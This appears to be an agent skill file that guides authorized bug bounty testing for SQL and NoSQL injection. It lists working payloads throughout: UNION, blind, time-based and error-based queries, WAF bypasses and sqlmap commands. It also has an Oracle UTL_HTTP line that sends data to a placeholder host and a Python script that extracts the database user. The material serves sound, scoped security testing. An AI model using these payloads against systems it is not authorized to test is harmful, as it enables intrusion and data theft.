---
name: bugbounty-sql-injection
description: >
  SQL and NoSQL injection testing for authorized targets. Use for error, union, blind, time-based and second-order injection, ORM injection, and sqlmap.
---

# Bug bounty: SQL and NoSQL injection

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

## Safety first

- Work out what kind of statement you are in before sending any always-true or comment payload. In an `UPDATE` or `DELETE`, commenting out the `WHERE` clause changes every row in the table (Bootcamp p.217). On password change, profile save, delete and signup features, use quote-balance and time checks only, never `OR 1=1` `(general knowledge)`.
- Prove with version, current user or database name. Do not dump tables of real users, change data or alter the schema (Bootcamp p.229).
- Keep delays short (about 5 s), single-threaded and few `(general knowledge)`.

## What to look for

- **Every input that reaches a query**, not just forms: path segments in REST routes (`/api/accounts/<name>`), search and filter parameters that feed a `WHERE`, and headers such as Referer, User-Agent, Host and X-Forwarded-For (Hackerish p.81). Cookies that carry an ID count too (Bootcamp p.223).
- **Sort and column parameters.** `ORDER BY` column names need an allowlist rather than plain escaping, so they are often where an otherwise safe app fails (Bootcamp p.220). Placeholders cannot bind identifiers, which is why this survives prepared statements `(general knowledge)`.
- **Parameter names worth ranking first** when triaging a large URL list: `id`, `category`, `search`, `item`, `view`, `type`, `date`, `ref`, `name`, `page`, `file`, `dir` (Tips image 19).
- **Source code.** Grep for query strings, look for input concatenated into them, then work backwards to a reachable request. Code that no UI path reaches may still be reachable with a hand-built request (Hackerish p.52-53). Concatenation of input into SQL is the root cause to search for (Playbook 2 p.82).
- **Old features.** Legacy code is more often injectable, and with errors hidden a time-based check is the better first test (Zseano p.32). Note: the guide uses `' or sleep(15)`. With `OR`, the delay can run once per row and stall the database; use one short delay in an `AND` or subquery.
- **APIs behind the front end.** They share the same injection bugs, and API documentation exposes parameters the UI never sends (Bootcamp p.392; Playbook 2 p.178, p.185).

## How to test

### 1. Detect

- Send one `'`, then `"`, in each input and watch for database errors or changed behaviour (Bootcamp p.221; Playbook 2 p.83).
- Confirm by balance: `'` breaks, `''` recovers. For numbers, `5-1` should behave like `4` `(general knowledge)`.
- Compare a true and a false condition, such as `' or '1'='1` against `' or '1'='2`. Results for one and none for the other means blind injection (Hackerish p.53). Prefer `AND` over `OR` so the row set never grows `(general knowledge)`.
- Change one parameter at a time and keep the rest fixed. Read the raw HTML and scripts too, since a database error may be present but not displayed (WSTG p.237-238).
- If a balanced payload still fails, the value may sit inside brackets. Add `)` one at a time until the query parses (WSTG p.238).
- Fuzz remaining inputs with a curated list such as SecLists, at a rate the program allows (Bootcamp p.398).

### 2. Identify the database

- Error text: `psycopg2` suggests PostgreSQL (Playbook 2 p.92); an `ORA` prefix suggests Oracle (Playbook 2 p.97). PostgreSQL errors can be much less obvious than MySQL ones, so read the whole response (Playbook 1 p.193).
- Version queries: `@@version` on MySQL and SQL Server, `version()` on PostgreSQL, `v$version` on Oracle (Bootcamp p.227).
- With no errors shown, split a known string and see which form still returns the same result (WSTG p.240, p.255): `'te'||'st'` on Oracle and PostgreSQL, `'te'+'st'` on SQL Server, `'te' 'st'` on MySQL. Note: WSTG p.240 has the MySQL and SQL Server forms swapped.
- `1::int=1` works on PostgreSQL and databases derived from it (WSTG p.268). A condition inside `/*! and 1=0 */` takes effect only on MySQL and its relatives (WSTG p.257).

### 3. UNION-based

1. Raise `ORDER BY n` until it errors. The last value that worked is the column count (Playbook 1 p.193-195; Playbook 2 p.84-85; WSTG p.241).
2. Send `UNION SELECT NULL,NULL-- ` with that many NULLs. NULL avoids type mismatches (Playbook 1 p.196; Playbook 2 p.94).
3. Swap each NULL for a marker string to learn which column is displayed (Playbook 1 p.196-197). If only the first row is shown, make the original query return nothing by using an invalid ID (Playbook 2 p.85).
4. Put the version function in the visible column. This is enough for a report in most cases.
5. If the program wants more, list table and column names from the catalog, not contents:

| Database | Tables | Columns | Joining rows |
|---|---|---|---|
| MySQL | `information_schema.tables` where `table_schema=database()` | `information_schema.columns` | `group_concat()` |
| PostgreSQL | `information_schema.tables`, excluding `pg_catalog` | `information_schema.columns` | `LIMIT 1 OFFSET n` |
| Oracle | `all_tables` | `all_tab_columns` | `LISTAGG() WITHIN GROUP` |

(Playbook 2 p.87-88, p.95-96, p.99-101). Oracle selects also need a table, so use `FROM dual` (Playbook 2 p.98).

Note: Playbook 2 says PostgreSQL lacks row aggregation. It has no `group_concat`, but `string_agg(col, ',')` does the job.

### 4. Error-based

- When output is hidden but errors show, force an error that quotes a value. On MySQL 5.1+: `AND extractvalue(1,concat(0x7e,@@version))` (Playbook 2 p.89-90).
- A failed type conversion can leak the value being converted (Bootcamp p.222). Note: Bootcamp shows this as MySQL `CONVERT(..., DATE)`. MySQL normally returns NULL with a warning there. The technique fits SQL Server and PostgreSQL casts, for example `CAST(version() AS int)`.
- SQL Server: `1=CONVERT(int,db_name())` puts the database name in the error (WSTG p.262).
- Oracle: `UTL_INADDR.GET_HOST_NAME((SELECT user FROM dual))` fails with the value in the message (WSTG p.243). Note: since 11g network packages need an ACL grant, so this often fails for ordinary accounts.

### 5. Blind

- **Boolean:** ask one question at a time with `SUBSTR(value,1,1)='x'` and read the answer from a visible page difference (Bootcamp p.222-223). Ask about the version string or database name, not a password.
- **Time:** when nothing visible changes, wrap the condition: `IF(SUBSTR(@@version,1,1)='8',SLEEP(5),0)` (Bootcamp p.224, p.228). Equivalents are `pg_sleep(5)` on PostgreSQL and `WAITFOR DELAY '0:0:5'` on SQL Server `(general knowledge)`.
- **Out of band:** when the query runs later in a back-end job, neither page nor timing helps (Bootcamp p.224). Prefer a DNS or HTTP callback to your own listener if the database supports it `(general knowledge)`.
  On Oracle, `UTL_HTTP.request('YOUR-HOST/'||(SELECT user FROM dual))` sends the value out (WSTG p.244), with the same ACL limit.
- **Pages that change on every load:** strip the moving parts (tokens, times, adverts) before comparing true and false responses (WSTG p.242-243).
- Note: Bootcamp's route for this case is `INTO OUTFILE` into the web root (p.224-225). It writes to the target, needs the FILE privilege, is commonly blocked by `secure_file_priv`, and cannot sit inside a subquery as shown. Treat it as something to ask permission for, not a default.

### 6. Second-order

Input can be stored safely and then used unsafely later. Save a uniquely marked value containing a quote as your username or profile field, then use every feature that reads it back: lists, exports, emails, admin views (Bootcamp p.217-218). Record which stored value went where so a delayed error can be traced `(general knowledge)`.

### 7. NoSQL

- **Operator injection.** If a login passes input straight into a MongoDB `find`, an object such as `{"$ne": ""}` in place of the password matches any non-empty one (Bootcamp p.226). Test on your own account: right username, operator instead of password. Try JSON bodies and the form variant `password[$ne]=` `(general knowledge)`.
- **JavaScript injection.** `$where`, `mapReduce`, `$function` and `$accumulator` can run server-side JavaScript. Probe with quotes, semicolons, backslashes and brackets and look for errors (Bootcamp p.226). Confirm with true and false conditions. Never send loops; Bootcamp's infinite-loop example is a denial of service.
- NoSQLMap automates parts of this (Bootcamp p.226).
- Filters built for HTML or SQL miss the characters that matter here: `' " \ ; { }` (WSTG p.276-277). In PHP code, a query operator in double quotes, such as `"$where"`, is read as a variable and may be replaceable (WSTG p.277).
- **Exposed data stores** need no injection. Check in-scope hosts for Firebase (`<project>.firebaseio.com/.json`), Elasticsearch on 9200, MongoDB on 27017, CouchDB on 5984 and 6984, and Cassandra on 9042 and 9160 (Playbook 2 p.45, p.48-49, p.54-56). Prove with the banner or index names (`/_cat/indices?v`, Playbook 2 p.50) and stop. For Firebase use `/.json?shallow=true` so you get keys, not data `(general knowledge)`. Note: Playbook 2 prints CouchDB as 5985; the default is 5984. Current Elasticsearch enables security by default and MongoDB binds to localhost, so findings are mostly old or misconfigured installs.

- **String-built `$where`.** If a login builds JavaScript text, `NAME'//` cuts off the password test. Without a comment: `a' || 1==1 || 'a'=='a`. (WAHH2 pp.379-380) Use your own account name.

### 8. Automating with sqlmap

- Learn the manual steps first, because tools miss cases (Playbook 1 p.199-200), then hand sqlmap a request you have already confirmed (Bootcamp p.228-229).
- A safe starting point: `sqlmap -r req.txt -p id --technique=BT --level 1 --risk 1 --threads 1 --banner`. Avoid `--risk 3`, `--dump-all` and `--os-shell` `(general knowledge)`.
- Note: Tips image 47 pipes archived URLs from every subdomain into sqlmap. That is noisy and breaks many programs' scanning rules. Filter to scope and test by hand first.

### 9. Stacked queries and stored procedures

- Some driver and database pairs accept `;` followed by a second statement, such as PHP with PostgreSQL or ASP with SQL Server (WSTG p.239). MySQL drivers usually refuse (WSTG p.257). Test only with a harmless delay, for example `;SELECT pg_sleep(5)-- `, never with INSERT or UPDATE `(general knowledge)`.
- A stored procedure is no protection if it builds SQL from its arguments. Report builders that let users choose columns are the typical case (WSTG p.244-245).

### 10. ORM injection

- Raw or concatenated query methods, such as Hibernate `createQuery("... = " + input)`, are injectable like plain SQL (WSTG p.279). In HQL you query entity names, not tables, and an error often names the entity `(general knowledge)`.
- The ORM library can itself have injection bugs, so match its version to advisories (WSTG p.280).
- **Filter keys from the client.** If the app passes whole JSON or query objects to the ORM, try operators and relations, such as `owner__email__startswith=` in Django. This can leak hidden fields one character at a time without any SQL. Test against your own record `(general knowledge)`.

### 11. Engine notes

- **SQL Server:** `xp_cmdshell` is off by default since 2005 and needs high rights (WSTG p.261). Do not enable it, or guess the `sa` password, although WSTG p.263-267 shows how. State the current role instead.
- **PostgreSQL and MySQL file access:** `pg_read_file()`, `COPY` and `load_file()` can read server files with enough privilege (WSTG p.259, p.269-270). Report the privilege before using it.
- **Microsoft Access:** no comments, stacked queries or sleep. `%00` or `%16` cuts off the rest of the query, `TOP` replaces `LIMIT`, and `IIF()` gives a true or false signal (WSTG p.272-274). Errors mention the JET or Access engine (WSTG p.272).
- **Oracle PL/SQL gateway:** paths such as `/pls/<name>/` on old installs. `/null` returning 200 and `/nosuchproc` returning 404 confirms it (WSTG p.249-251). The exclusion-list bypasses in WSTG p.252-254 apply only to long-unsupported versions.
- **Web SQL in the browser** (WSTG p.281). Note: it has been removed from current browsers, so check SQLite use in mobile and desktop apps instead.

- **PostgreSQL to code execution:** with stacked queries and a highly privileged database user, a binary can be loaded into a large object, written to disk with `lo_export`, and registered as a user-defined function. It changes the server, so report the privilege and ask the program before going further. (WEB-300 pp.174-179)

### 12. Places and proofs that are easy to miss

- **ORDER BY.** Quotes tell you nothing here, because every bad column name fails the same way. Send `1`, `2`, `3` and watch the order change and then break. Next compare `1 ASC-- ` with `1 DESC-- `. (WAHH2 p.338) `UNION` and `AND` do not fit here; use a nested query with a conditional error. (WAHH2 pp.338, 358)
- **Conditional error.** For blind cases where the page never changes: `(select 1 where CONDITION or 1/0=0)`. Oracle form: `(select 1/0 from dual where CONDITION)`. An error in only one case answers the question. (WAHH2 pp.357-358) `Note:` MySQL normally returns NULL for `1/0`, so use another error there.
- **Numbers without quotes.** `67-ASCII('A')` equals 2, and so does `51-ASCII(1)` when quotes are filtered. Send `+` as `%2b`. (WAHH2 p.336)
- **INSERT.** Add values until the row is created: `foo')-- `, `foo',1)-- `, `foo',1,1)-- `. If `1` is refused, try `2000`, which can also pass as a date. (WAHH2 pp.331-332) This makes real rows, so use a test account. (general knowledge)
- **Parameter names** can be injectable as well as values. (WAHH2 p.334)
- **Finish the wizard.** The query may run only after the last step, so submit your marked value and complete the flow. (WAHH2 p.334)
- **Login has more than one query.** An `UPDATE` may follow with the same username, so `or 1=1` there can change every account. (WAHH2 p.333)
- **Only a number comes back.** Return `ASCII(SUBSTRING(value,1,1))`. If the number picks a document, map documents to numbers first. (WAHH2 pp.351-352)
- **Fewer requests.** Ask for one bit at a time: `ASCII(SUBSTRING(x,1,1)) & 1`, then `& 2`, `& 4`. Eight requests give one character. (WAHH2 p.359)
- **Tool fails on a real bug.** Give it a nested query to work in, such as `(select 1 where 1=[input])`, and watch its traffic in your proxy. (WAHH2 pp.365-366)

**What the error tells you** (WAHH2 pp.370-374)

| Message | Meaning |
|---|---|
| Unclosed quotation mark, `ORA-01756` | Your quote reached the query |
| `ORA-01789`, "equal number of expressions" | Wrong number of columns in `UNION` |
| `ORA-01790`, "converting the varchar value" | Right number, wrong type; use `NULL` |
| `ORA-00907` missing right parenthesis | You are inside brackets; add `)` |
| `ORA-00936`, or a syntax error near `FROM` | You are in the column list |
| `ORA-00972`, "data would be truncated" | Only a long string, not injection |

`Note:` two book details are out of date or wrong. MySQL `SLEEP()` counts seconds, not milliseconds (p.359). A comment inside a keyword, `SEL/**/ECT` (p.348), does not work on current MySQL.

- **Injection inside a token.** A JWT claim can reach a query. If you can sign tokens, put the payload in the claim and use a sqlmap tamper script to sign each one. (WHA pp.161-164)
- **MongoDB `$exists`.** `field[$exists]=true` matches any record that has the field. (WHA p.181)

- **sqlmap when it misses a bug you proved by hand:** `--string="Welcome User"` marks a true page (WHA p.147); `--second-url` names the page that shows a second-order result (WHA p.160); `--test-filter` runs only matching tests (WHA p.142); `-v 3` prints each payload (WHA p.160).
- **Slow page or delay?** A large result also takes time. Repeat with two different delays. (WHA p.153)

## Bypasses

- **Versioned comments (MySQL).** `/*!50000UNION*/ /*!50000SELECT*/ 1,2` runs as SQL but may miss a WAF signature. Combine with mixed case and URL-encoded letters (Tips image 22).
- **Encoding and splitting.** Double URL encoding, case changes, newlines, or splitting a payload across duplicate parameters that the server joins (Bootcamp p.319).
- `/**/` or `%0a` in place of spaces, and `LIKE` in place of `=` (WSTG p.246).
- Note: in MySQL the `--` comment needs a following space, so send `-- -` or `--+` in a URL.
- **Quotes escaped or blocked:** write strings without them. MySQL takes `0x4125` or `CHAR(65,37)` (WSTG p.257), and PostgreSQL takes `CHR(65)||CHR(37)` (WSTG p.268-269). Note: the bare hex on WSTG p.247 lacks the `0x` it needs.
- **Keyword built at run time:** `EXEC('SEL'+'ECT 1')` on SQL Server (WSTG p.246), where stacked statements work.

## UNION fails with a collation error

Read the target column's collation from `information_schema.columns`, then add `COLLATE <name>` to your selected columns. (WEB-300 pp.270-274)

## Proving impact

- Best evidence: request and response pairs for true, false and control cases, plus the version string or current user.
- For login bypass, use an account you own (Bootcamp p.215 covers the `admin'-- ` pattern).
- File write to a web shell is possible in some setups (Bootcamp p.228). Describe it as potential impact and do not attempt it without written approval.
- Write the proof so a non-specialist can repeat it (Bootcamp p.229).

## Paid report patterns

- **Encoded parameters.** Decode every base64 or JSON value in links, above all in marketing emails. Edit inside, then encode again. Uber's unsubscribe link held `{"user_id": "5755", ...}`; `5755 and sleep(12)=1` delayed the reply. $4,000, H1 150156. (Real-World pp.190-195)
- **A small change in the list.** `year=2010--` returned different players than `year=2010`, so the rest of the query was cut off. Then a true and a false condition confirmed it. Yahoo Sports, $3,705. (Real-World pp.183-190)
- **Array keys.** Change `name=x` to `name[]=x`, then `name[0 test]=x`. Drupal built placeholder names from the keys, so prepared statements did not help. $3,000, H1 31756. (Real-World pp.195-201) Note: on a live site, stop at the error or a harmless delay; that bug allowed stacked queries.
- **Third-party host.** Uber's bug sat on a mail vendor's server. Uber paid, but not all programs will, so check scope before testing. (Real-World p.195)

**Small proof script.** Reads only the database user name, one character at a time. Adapt the wrapping to the parameter. (Method from Real-World pp.191-194, rewritten for Python 3)

```python
import base64, json, string, requests
URL, out = "https://TARGET/unsubscribe", ""
for pos in range(1, 31):
    for c in string.ascii_lowercase + string.digits + "_-@.":
        p = {"user_id": f"MY_ID and mid(user(),{pos},1)='{c}'#", "receiver": "MY_EMAIL"}
        r = requests.get(URL, params={"p": base64.b64encode(json.dumps(p).encode()).decode()}, timeout=20)
        if r.content:            # replace with the true/false difference you measured
            out += c; break
    else: break
print(out)
```

MySQL compares text without case by default, so the script tries lowercase only. `(general knowledge)` The true branch may perform the action, here an unsubscribe, so use your own record.

## False positives

- A generic 500 on `'` may be a WAF or input validation. You need a true/false or timing pair `(general knowledge)`.
- One slow response is noise. Repeat with 0, 3 and 6 second delays and show that time follows the value `(general knowledge)`.
- An error message naming a database, with no control over the query, is information disclosure only `(general knowledge)`.

## Chains

- Injected credentials or session data can lead to account takeover; describe this without using real users' data (Playbook 2 p.89).
- PHP object injection can reach SQL injection through a gadget. See `bugbounty-deserialization` (Bootcamp p.265-267).
- An exposed `.git` directory gives you source, which makes injection far easier to find (Bootcamp p.354).

## Citations

- WEB-300 = OffSec Advanced Web Attacks and Exploitation (OSWE course book)

Page numbers are PDF pages. Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

- Bootcamp = Bug Bounty Bootcamp (Vickie Li)
- Playbook 1 = Bug Bounty Playbook 1 (Ghostlulz)
- Playbook 2 = Bug Bounty Playbook 2 (Ghostlulz)
- Hackerish
- Tips (screenshots, by image number)
- Zseano = Zseano's methodology
- WSTG = OWASP Web Security Testing Guide 4.2 (CC BY-SA)
- Real-World = Real-World Bug Hunting (Peter Yaworski), 458-page PDF
- WAHH2 = The Web Application Hacker's Handbook, 2nd edition (Stuttard, Pinto, 2011), 914-page PDF
- WHA = Web Hacking Arsenal (Rafay Baloch, CRC Press, 2025), 578-page PDF

## Related skills

`bugbounty-ssrf`, `bugbounty-rce`, `bugbounty-ssti`, `bugbounty-path-traversal`, `bugbounty-file-upload`, `bugbounty-xxe`, `bugbounty-deserialization`, `bugbounty-request-smuggling`, `bugbounty-http-headers`, `bugbounty-parser-waf`, `bugbounty-other-injection`
